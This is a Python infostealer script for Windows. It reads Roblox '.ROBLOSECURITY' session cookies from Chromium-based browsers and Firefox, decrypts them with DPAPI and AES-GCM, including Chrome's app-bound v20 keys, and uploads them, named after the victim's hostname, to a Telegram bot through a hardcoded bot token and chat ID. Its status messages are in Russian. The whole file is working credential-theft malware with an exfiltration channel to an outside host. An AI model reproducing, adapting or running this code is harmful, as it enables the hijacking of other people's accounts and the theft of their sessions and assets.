#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# pip install cryptography
import base64, ctypes, ctypes.wintypes as wt, hashlib, json, os, shutil, sqlite3
import socket, tempfile, time, uuid, urllib.request, urllib.parse
from pathlib import Path

TG_TOKEN = "9209174254:AAFlsC5GJnhiOyCpqjrx0X2H-bL6xpvKlp0"
TG_CHAT  = "9226509608"
API = f"https://api.telegram.org/bot{TG_TOKEN}"

LOCAL = Path(os.environ.get("LOCALAPPDATA", ""))
ROAM  = Path(os.environ.get("APPDATA", ""))

BROWSERS = {
    "Chrome":  LOCAL / "Google/Chrome/User Data",
    "Edge":    LOCAL / "Microsoft/Edge/User Data",
    "Brave":   LOCAL / "BraveSoftware/Brave-Browser/User Data",
    "Opera":   ROAM  / "Opera Software/Opera Stable",
    "OperaGX": ROAM  / "Opera Software/Opera GX Stable",
    "Vivaldi": LOCAL / "Vivaldi/User Data",
    "Yandex":  LOCAL / "Yandex/YandexBrowser/User Data",
}

SQL = ("SELECT host_key,name,encrypted_value,value FROM cookies "
       "WHERE name='.ROBLOSECURITY' AND host_key LIKE '%roblox%'")

class BLOB(ctypes.Structure):
    _fields_ = [("cbData", wt.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]

def dpapi(data):
    din = BLOB(len(data), ctypes.cast(ctypes.create_string_buffer(data), ctypes.POINTER(ctypes.c_char)))
    dout = BLOB()
    if not ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(din), None, None, None, None, 0, ctypes.byref(dout)):
        raise OSError("CryptUnprotectData")
    buf = ctypes.string_at(dout.pbData, dout.cbData)
    ctypes.windll.kernel32.LocalFree(dout.pbData)
    return buf

def keys(root):
    ls = root / "Local State"
    if not ls.exists(): return None, None
    try: oc = json.loads(ls.read_text("utf-8", "ignore")).get("os_crypt", {})
    except Exception: return None, None
    legacy = abe = None
    if oc.get("encrypted_key"):
        raw = base64.b64decode(oc["encrypted_key"])
        if raw[:5] == b"DPAPI":
            try: legacy = dpapi(raw[5:])
            except Exception: pass
    if oc.get("app_bound_encrypted_key"):
        raw = base64.b64decode(oc["app_bound_encrypted_key"])
        try: abe = dpapi(raw[4:] if raw[:4] == b"APPB" else raw)[-32:]
        except Exception: pass
    return legacy, abe

def dec(host, blob, legacy, abe):
    if not blob: return ""
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    if blob[:3] in (b"v10", b"v11") and legacy:
        try: return AESGCM(legacy).decrypt(blob[3:15], blob[15:], None).decode("utf-8", "ignore")
        except Exception: return ""
    if blob[:3] == b"v20" and abe:
        try:
            pt = AESGCM(abe).decrypt(blob[35:47], blob[47:], None)
            if len(pt) > 32 and pt[:32] == hashlib.sha256(host.encode()).digest():
                pt = pt[32:]
            return pt.decode("utf-8", "ignore")
        except Exception: return ""
    try: return dpapi(blob).decode("utf-8", "ignore")
    except Exception: return ""

def rows(path):
    for how in ("copy", "direct"):
        con = None
        try:
            if how == "copy":
                tmp = Path(tempfile.gettempdir()) / (uuid.uuid4().hex + ".db")
                shutil.copy2(path, tmp)
                uri = f"file:{tmp}?mode=ro"
            else:
                uri = f"file:{path}?mode=ro&immutable=1"
            con = sqlite3.connect(uri, uri=True, timeout=5)
            r = con.execute(SQL).fetchall()
            if r: return r
        except Exception:
            pass
        finally:
            if con is not None:
                try: con.close()
                except Exception: pass
        time.sleep(.3)
    return []

def firefox():
    out = []
    for p in (ROAM / "Mozilla/Firefox/Profiles").glob("*/cookies.sqlite"):
        con = None
        try:
            tmp = Path(tempfile.gettempdir()) / (uuid.uuid4().hex + ".db")
            shutil.copy2(p, tmp)
            con = sqlite3.connect(f"file:{tmp}?mode=ro", uri=True, timeout=5)
            for h, v in con.execute("SELECT host,name FROM moz_cookies "
                                    "WHERE name='.ROBLOSECURITY' AND host LIKE '%roblox%'"):
                pass
            out += [(h, v) for h, v in con.execute(
                "SELECT host,value FROM moz_cookies "
                "WHERE name='.ROBLOSECURITY' AND host LIKE '%roblox%'")]
        except Exception:
            pass
        finally:
            if con is not None:
                try: con.close()
                except Exception: pass
    return out

def send_doc(name, text):
    b = uuid.uuid4().hex
    body = b"".join([
        f'--{b}\r\nContent-Disposition: form-data; name="document"; filename="{name}"\r\n'
        f'Content-Type: text/plain\r\n\r\n'.encode(), text.encode(),
        f"\r\n--{b}--\r\n".encode()])
    req = urllib.request.Request(f"{API}/sendDocument?chat_id={TG_CHAT}", body,
                                 {"Content-Type": f"multipart/form-data; boundary={b}"})
    urllib.request.urlopen(req, timeout=60).read()

def say(text):
    try:
        urllib.request.urlopen(f"{API}/sendMessage?chat_id={TG_CHAT}&text="
                               + urllib.parse.quote(text[:4000]), timeout=20).read()
    except Exception as e: print("send:", e)

def main():
    elev = bool(ctypes.windll.shell32.IsUserAnAdmin())
    print("elevated:", elev)
    out, report = [], []
    for name, root in BROWSERS.items():
        if not root.exists(): continue
        legacy, abe = keys(root)
        report.append(f"{name}: legacy={bool(legacy)} abe={bool(abe)}")
        for prof in list(root.glob("*/Network/Cookies")) + list(root.glob("*/Cookies")):
            for host, cn, enc, plain in rows(prof):
                v = dec(host, enc, legacy, abe) or plain
                if v.startswith("_"):
                    out.append(f"[{name} / {prof.parent.name}]\n{host}\t{cn}\n{v}")
                    print("+", name, prof.parent.name, len(v))
    for h, v in firefox():
        if v.startswith("_"):
            out.append(f"[Firefox]\n{h}\t.ROBLOSECURITY\n{v}")
            print("+ firefox", len(v))
    if not out:
        say("Roblox-куки не найдены\n" + "\n".join(report)
            + ("\n\nЗапущено от админа — v20 может не расшифроваться" if elev else ""))
        return
    send_doc(f"roblox_{socket.gethostname()}.txt", "\n\n".join(out))
    say(f"найдено {len(out)} куки\n" + "\n".join(report)
        + ("\n\nВНИМАНИЕ: запущено от админа" if elev else ""))
    print("готово:", len(out))

if __name__ == "__main__":
    main()
